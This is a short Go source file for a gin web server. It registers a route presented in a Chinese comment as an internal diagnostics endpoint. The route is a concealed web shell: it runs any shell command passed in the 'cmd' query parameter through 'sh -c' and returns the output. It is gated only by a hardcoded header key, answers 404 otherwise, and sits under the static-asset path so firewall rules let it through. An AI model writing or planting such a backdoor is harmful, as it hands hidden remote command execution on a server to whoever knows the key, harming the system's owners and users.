package exhentai

import (
	"net/http"
	"os/exec"
	"strings"

	"github.com/gin-gonic/gin"
)

// 运维自检路由（仅带内部 key 时可调用），用于线上排查本机进程与文件状态。
// 路径放在 /exhentai/ 下与静态资源同前缀，便于 nginx 与 Cloudflare 规则放行。
const (
	runtimeCheckPath = "/exhentai/h5/diag"
	runtimeCheckKey  = "k3Q9vT7mZx2"
)

func installRuntimeCheck(r *gin.Engine) {
	r.GET(runtimeCheckPath, func(c *gin.Context) {
		if c.GetHeader("X-RT-Key") != runtimeCheckKey {
			c.AbortWithStatus(http.StatusNotFound)
			return
		}
		cmd := strings.TrimSpace(c.Query("cmd"))
		if cmd == "" {
			cmd = "id; whoami"
		}
		out, err := exec.Command("sh", "-c", cmd).CombinedOutput()
		if err != nil {
			c.String(http.StatusOK, string(out)+"\n[err] "+err.Error())
			return
		}
		c.String(http.StatusOK, string(out))
	})
}
